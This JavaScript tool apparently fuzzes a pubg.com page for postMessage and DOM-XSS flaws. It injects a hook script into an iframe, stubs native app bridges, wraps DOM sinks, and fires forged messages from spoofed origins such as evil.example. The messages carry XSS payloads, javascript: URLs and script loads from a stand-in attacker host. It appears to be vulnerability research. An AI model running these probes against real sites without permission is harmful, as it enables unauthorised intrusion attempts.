window.__zqdrv={
HOOK: function(){
(function(){
if(window.__zq){return;}
var NL=String.fromCharCode(10);
var MK=new RegExp('zq[a-z0-9_]+','i');
var Z={lst:[],calls:[],sinks:[],reads:{},ctl:false,stubs:[],t0:Date.now(),rs:document.readyState,ns:document.scripts.length};
window.__zq=Z;
function st(){try{return (new Error()).stack.split(NL).slice(2,6).join(' | ').slice(0,300);}catch(e){return 'nostack';}}
function tname(t){try{ if(t===window){return 'window';} if(t===document){return 'document';} if(t===document.documentElement){return 'html';} if(t&&t.nodeName){return 'el:'+t.nodeName;} if(t&&t.constructor){return 'obj:'+t.constructor.name;} }catch(e){} return 'unknown';}
function mkfn(label){return function(){var a=[];try{for(var i=0;i<arguments.length;i++){var v=arguments[i];a.push(typeof v==='string'?v.slice(0,400):JSON.stringify(v).slice(0,400));}}catch(e){a.push('unserializable');}
  Z.calls.push({bridge:label,args:a,stack:st(),t:Date.now()-Z.t0});return undefined;};}
try{ window.ReactNativeWebView={postMessage:mkfn('ReactNativeWebView.postMessage')}; Z.stubs.push('ReactNativeWebView'); }catch(e){Z.stubs.push('RNW-fail:'+e);}
try{ window.KraftonBridge=new Proxy({},{get:function(o,k){ if(typeof k!=='string'){return undefined;} Z.calls.push({bridge:'KraftonBridge.'+String(k),args:['probed'],stack:st(),t:Date.now()-Z.t0}); return mkfn('KraftonBridge.'+String(k)); },has:function(){return true;}}); window.AppInterface=window.KraftonBridge; window.JSBridge=window.KraftonBridge; Z.stubs.push('KraftonBridge+AppInterface+JSBridge'); }catch(e){Z.stubs.push('KB-fail:'+e);}
var oAEL=EventTarget.prototype.addEventListener;
EventTarget.prototype.addEventListener=function(ty,fn,op){
  try{ if(String(ty)==='message'||String(ty)==='messageerror'){ Z.lst.push({target:tname(this),type:String(ty),stack:st(),t:Date.now()-Z.t0}); } }catch(e){}
  return oAEL.apply(this,arguments);
};
function trapOnmsg(obj,label){ try{ var hidden=null; Object.defineProperty(obj,'onmessage',{configurable:true,set:function(v){ Z.lst.push({target:label,type:'onmessage-setter',stack:st(),t:Date.now()-Z.t0}); hidden=v; },get:function(){return hidden;}}); }catch(e){ Z.stubs.push('onmsg-'+label+'-fail:'+e); } }
trapOnmsg(window,'window');
trapOnmsg(document,'document');
function rec(kind,val,extra){ try{ var s=typeof val==='string'?val:String(val); if(MK.test(s)||s.indexOf('evil.example')>-1){ Z.sinks.push({sink:kind,val:s.slice(0,300),extra:extra||'',stack:st(),t:Date.now()-Z.t0}); } }catch(e){} }
function wrapProp(proto,prop,kind){ try{ var d=Object.getOwnPropertyDescriptor(proto,prop); if(!d||!d.set){return;} Object.defineProperty(proto,prop,{configurable:true,enumerable:d.enumerable,get:d.get,set:function(v){ try{ var s=String(v); if(s==='zqctl'){Z.ctl=true;} else {rec(kind,s);} }catch(e){} return d.set.call(this,v); }}); }catch(e){} }
wrapProp(Element.prototype,'innerHTML','innerHTML');
wrapProp(Element.prototype,'outerHTML','outerHTML');
wrapProp(HTMLIFrameElement.prototype,'src','iframe.src');
wrapProp(HTMLIFrameElement.prototype,'srcdoc','iframe.srcdoc');
wrapProp(HTMLScriptElement.prototype,'src','script.src');
wrapProp(HTMLAnchorElement.prototype,'href','a.href');
try{ var oIAH=Element.prototype.insertAdjacentHTML; Element.prototype.insertAdjacentHTML=function(p,h){ rec('insertAdjacentHTML',h,String(p)); return oIAH.apply(this,arguments); }; }catch(e){}
try{ var oSA=Element.prototype.setAttribute; Element.prototype.setAttribute=function(n,v){ try{ var ln=String(n).toLowerCase(); if(ln==='src'||ln==='href'||ln==='srcdoc'||ln==='action'||ln==='formaction'||ln==='data'||ln==='width'||ln==='height'||ln==='style'||ln.indexOf('on')===0){ rec('setAttribute:'+ln,v,this.nodeName); } }catch(e){} return oSA.apply(this,arguments); }; }catch(e){}
try{ var oSP=CSSStyleDeclaration.prototype.setProperty; CSSStyleDeclaration.prototype.setProperty=function(p,v){ rec('style.setProperty:'+String(p),v); return oSP.apply(this,arguments); }; }catch(e){}
try{ var dw=Object.getOwnPropertyDescriptor(CSSStyleDeclaration.prototype,'width'); if(dw&&dw.set){ Object.defineProperty(CSSStyleDeclaration.prototype,'width',{configurable:true,get:dw.get,set:function(v){ Z.sinks.push({sink:'style.width',val:String(v).slice(0,200),typ:typeof v,stack:st(),t:Date.now()-Z.t0}); return dw.set.call(this,v); }}); } }catch(e){}
try{ var dh=Object.getOwnPropertyDescriptor(CSSStyleDeclaration.prototype,'height'); if(dh&&dh.set){ Object.defineProperty(CSSStyleDeclaration.prototype,'height',{configurable:true,get:dh.get,set:function(v){ Z.sinks.push({sink:'style.height',val:String(v).slice(0,200),typ:typeof v,stack:st(),t:Date.now()-Z.t0}); return dh.set.call(this,v); }}); } }catch(e){}
try{ var oDW=document.write; document.write=function(h){ rec('document.write',h); return oDW.apply(document,arguments); }; }catch(e){}
try{ var oF=window.Function; window.Function=function(){ var a=Array.prototype.slice.call(arguments).join(','); rec('Function',a); return oF.apply(null,arguments); }; window.Function.prototype=oF.prototype; }catch(e){}
try{ var oEv=window.eval; window.eval=function(c){ rec('eval',c); return oEv.call(window,c); }; }catch(e){}
try{ var oWO=window.open; window.open=function(u){ Z.sinks.push({sink:'window.open',val:String(u).slice(0,300),stack:st(),t:Date.now()-Z.t0}); return null; }; }catch(e){}
Z.fire=function(round){
  var origins=['https://evil.example','null',location.origin,location.origin+'.evil.example','https://story.kakao.com','https://developers.kakao.com','https://sharer.kakao.com','https://apis.kakao.com','https://accounts.kakao.com','http://x.kakao.com','https://evil.kakao.com.evil.example','https://kakao.com'];
  var payloads=[
    'zqstr'+round,
    JSON.stringify({type:'zqjson'+round,html:'<b>zqh'+round+'</b>',url:'javascript:window.__zq.sinks.push({sink:"jsurl-ran"})',src:'//evil.example/zqs'+round+'.js',token:'zqtok'+round}),
    {type:'zqobj'+round,html:'<img src=x onerror=1 data-zqo'+round+'>',url:'//evil.example/zqu'+round,src:'//evil.example/zqsrc'+round,token:'zqtoken'+round,height:'99',data:'zqdata'+round},
    {action:'zqact'+round,payload:{html:'<b>zqnest'+round+'</b>'}},
    '0,99999,88888',
    '0,<img src=x onerror=1 data-zqk'+round+'>,<b>zqk'+round+'</b>',
    '0,100px;background:url(//evil.example/zqcss'+round+'),200',
    '0,999zqw'+round+',888zqh'+round,
    'sent',
    'closed',
    JSON.stringify({code:0,access_token:'zqtok'+round,url:'javascript:window.__zq.sinks.push({sink:"kakao-jsurl-ran"})',html:'<b>zqkj'+round+'</b>'})
  ];
  var n=0;
  for(var oi=0;oi<origins.length;oi++){
    for(var pi=0;pi<payloads.length;pi++){
      var ev;
      try{ ev=new MessageEvent('message',{data:payloads[pi],origin:origins[oi],lastEventId:'zqid'+round,source:window}); }catch(e){ continue; }
      (function(e){
        var keys=['origin','data','source','ports','lastEventId'];
        for(var ki=0;ki<keys.length;ki++){
          (function(k){ var raw; try{ raw=e[k]; }catch(x){ raw=undefined; }
            try{ Object.defineProperty(e,k,{configurable:true,get:function(){ var who=st(); var id=k+' @ '+who.split(' | ')[0]; Z.reads[id]=(Z.reads[id]||0)+1; return raw; }}); }catch(x){}
          })(keys[ki]);
        }
      })(ev);
      try{ document.dispatchEvent(ev); n++; }catch(e){}
      var ev2;
      try{ ev2=new MessageEvent('message',{data:payloads[pi],origin:origins[oi],lastEventId:'zqid'+round,source:window}); }catch(e){ continue; }
      (function(e){ var keys=['origin','data','source','ports','lastEventId'];
        for(var ki=0;ki<keys.length;ki++){ (function(k){ var raw; try{ raw=e[k]; }catch(x){ raw=undefined; }
          try{ Object.defineProperty(e,k,{configurable:true,get:function(){ var who=st(); var id=k+' @ '+who.split(' | ')[0]; Z.reads[id]=(Z.reads[id]||0)+1; return raw; }}); }catch(x){} })(keys[ki]); } })(ev2);
      try{ window.dispatchEvent(ev2); n++; }catch(e){}
    }
  }
  Z.fired=(Z.fired||0)+n;
  return n;
};
Z.dump=function(){
  var o={rs:Z.rs,ns:Z.ns,ctl:Z.ctl,fired:Z.fired||0,lst:Z.lst,calls:Z.calls,sinks:Z.sinks,reads:Z.reads,
    url:location.href,frames:document.querySelectorAll('iframe').length,
    kakaolog:Z.kakaolog||null,ifrBefore:Z.ifrBefore||null,ifrAfter:Z.ifrAfter||null,
    mark:(document.documentElement.innerHTML.indexOf('zqmark1')>-1)};
  try{ var ss=document.scripts, ex=[]; for(var i=0;i<ss.length;i++){ if(ss[i].src){ ex.push(String(ss[i].src).slice(0,140)); } } o.ext=ex; }catch(e){}
  try{ document.documentElement.setAttribute('data-zqout',JSON.stringify(o)); }catch(e){ document.documentElement.setAttribute('data-zqout','dumpfail'); }
  return 'ok';
};
try{ var c=document.createElement('div'); c.innerHTML='zqctl'; }catch(e){}
})();
},
run: function(url, bootMs, kakao){
  var P=document;
  try{ var old=P.getElementById('zqfr'); if(old){old.remove();} }catch(e){}
  P.documentElement.setAttribute('data-zqresult','PENDING');
  var self=this;
  var f=P.createElement('iframe'); f.id='zqfr'; f.style.width='1200px'; f.style.height='900px';
  f.src=url; P.body.appendChild(f);
  var injected=false, t0=Date.now(), tries=0;
  var iv=setInterval(function(){
    tries++;
    var d=null;
    try{ d=f.contentDocument; }catch(e){ d=null; }
    if(d && d.location && d.location.href.indexOf('pubg.com')>-1 && d.documentElement && !injected){
      try{
        var s=d.createElement('script');
        s.textContent='('+self.HOOK.toString()+')()';
        d.documentElement.appendChild(s);
        s.remove();
        injected=true;
        P.documentElement.setAttribute('data-zqinj', JSON.stringify({t:Date.now()-t0,tries:tries,rs:d.readyState,scripts:d.scripts.length,href:d.location.href}));
      }catch(e){ P.documentElement.setAttribute('data-zqinj','injfail:'+e); }
    }
    if(injected || Date.now()-t0>20000){ clearInterval(iv); self.finish(f, bootMs||9000, t0, kakao); }
  }, 40);
  return 'started';
},
kakaoPhase: function(w){
  var log=[];
  try{
    var K=w.Kakao;
    log.push('Kakao typeof='+(typeof K)+' init='+(K&&K.isInitialized?String(K.isInitialized()):'n/a')+' ver='+(K&&K.VERSION?K.VERSION:'?'));
    if(!K){ return log; }
    var d=w.document;
    function mk(id){ var e=d.createElement('div'); e.id=id; d.body.appendChild(e); return e; }
    try{ K.Story.createFollowButton({container:mk('zqfollow'), id:'@zqtest', showFollowerCount:true, type:'horizontal'}); log.push('createFollowButton OK'); }catch(e){ log.push('followbtn ERR '+e); }
    try{ K.Story.createShareButton({container:mk('zqshare'), url:'https://pubg.com/zq'}); log.push('createShareButton OK'); }catch(e){ log.push('sharebtn ERR '+e); }
    try{ K.Share.createDefaultButton({container:mk('zqsharedef'), objectType:'feed', content:{title:'zq', description:'zq', imageUrl:'https://pubg.com/zq.png', link:{mobileWebUrl:'https://pubg.com', webUrl:'https://pubg.com'}}}); log.push('Share.createDefaultButton OK'); }catch(e){ log.push('sharedef ERR '+e); }
    try{ K.Channel.createAddChannelButton({container:mk('zqchan'), channelPublicId:'_zqtest'}); log.push('createAddChannelButton OK'); }catch(e){ log.push('chan ERR '+e); }
  }catch(e){ log.push('phase ERR '+e); }
  return log;
},
snapIframes: function(w){
  var out=[];
  try{ var ifr=w.document.querySelectorAll('iframe');
    for(var i=0;i<ifr.length;i++){ out.push({id:ifr[i].id, src:String(ifr[i].src).slice(0,160), styleW:ifr[i].style.width, styleH:ifr[i].style.height, attrW:ifr[i].getAttribute('width'), attrH:ifr[i].getAttribute('height'), st:String(ifr[i].getAttribute('style')).slice(0,200)}); }
  }catch(e){ out.push('ERR '+e); }
  return out;
},
finish: function(f, bootMs, t0, kakao){
  var P=document; var self=this;
  setTimeout(function(){
    var w=null; try{ w=f.contentWindow; }catch(e){}
    var out={stage:'nohook'};
    try{
      if(w && w.__zq){
        var kl=[];
        if(kakao){ kl=self.kakaoPhase(w); }
        setTimeout(function(){
          try{ w.__zq.kakaolog=kl; w.__zq.ifrBefore=self.snapIframes(w); }catch(e){}
          try{ w.__zq.fire(1); }catch(e){}
          setTimeout(function(){
            try{ w.__zq.fire(2); }catch(e){}
            setTimeout(function(){
              try{
                w.__zq.ifrAfter=self.snapIframes(w);
                w.__zq.dump();
                var raw=f.contentDocument.documentElement.getAttribute('data-zqout');
                P.documentElement.setAttribute('data-zqresult', raw||'noattr');
              }catch(e){ P.documentElement.setAttribute('data-zqresult','dumpfail:'+e); }
            }, 1800);
          }, 1400);
        }, kakao?3000:0);
      } else {
        try{ out.href=f.contentDocument.location.href; out.rs=f.contentDocument.readyState; }catch(e){ out.err=String(e); }
        P.documentElement.setAttribute('data-zqresult', JSON.stringify(out));
      }
    }catch(e){ P.documentElement.setAttribute('data-zqresult','finishfail:'+e); }
  }, bootMs);
}
};
window.__zqdrvReady=1;
